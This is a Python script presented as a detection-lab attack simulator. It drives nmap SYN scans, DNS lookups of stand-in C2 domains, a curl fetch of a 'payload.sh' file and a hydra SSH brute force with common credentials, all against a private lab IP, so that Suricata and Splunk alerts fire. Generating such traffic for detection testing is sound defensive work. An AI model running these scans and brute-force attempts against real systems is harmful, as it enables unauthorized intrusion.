#!/usr/bin/env python3
import subprocess
import time
import random
import sys

TARGET_IP = "192.168.64.128" # Default eth0 IP for Suricata monitoring

def print_banner():
    print("===========================================")
    print("⚔️  Detection Lab Attack Simulator ⚔️")
    print("===========================================\n")

def run_nmap_scan():
    print("[*] Simulating Network Service Discovery (T1046)...")
    try:
        subprocess.run(["nmap", "-sS", "-p", "1-1000", TARGET_IP], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("[+] Nmap SYN scan completed.")
    except FileNotFoundError:
        print("[-] Nmap not installed. Skipping.")

def run_dns_query():
    print("[*] Simulating C2 Communication (T1090.003)...")
    domains = ["malicious.xyz", "evil-c2.onion.ws", "bad-actor.tor2web.org"]
    for domain in domains:
        try:
            subprocess.run(["dig", domain], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(1)
        except FileNotFoundError:
            print("[-] Dig not installed. Skipping.")
    print("[+] Malicious DNS queries sent.")

def run_ssh_bruteforce():
    print("[*] Simulating SSH Brute Force (T1110)...")
    try:
        # Run a quick hydra burst using a few common passwords against root and invalid users
        with open("/tmp/passwords.txt", "w") as f:
            f.write("password\n123456\nadmin\n")
        with open("/tmp/users.txt", "w") as f:
            f.write("root\nadmin\nfakeuser\n")
            
        subprocess.run(["hydra", "-L", "/tmp/users.txt", "-P", "/tmp/passwords.txt", f"ssh://{TARGET_IP}", "-t", "4"], 
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("[+] SSH brute-force attempt completed.")
    except FileNotFoundError:
        print("[-] Hydra not installed. Skipping.")

def run_http_download():
    print("[*] Simulating Ingress Tool Transfer (T1105)...")
    try:
        subprocess.run(["curl", "-s", f"http://{TARGET_IP}/payload.sh"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("[+] Fake payload download attempted.")
    except FileNotFoundError:
        pass

def main():
    print_banner()
    print(f"Targeting: {TARGET_IP}\n")
    
    run_nmap_scan()
    time.sleep(2)
    
    run_dns_query()
    time.sleep(2)
    
    run_http_download()
    time.sleep(2)
    
    run_ssh_bruteforce()
    
    print("\n[!] Attack simulation complete. Check Splunk for alerts!")

if __name__ == "__main__":
    main()
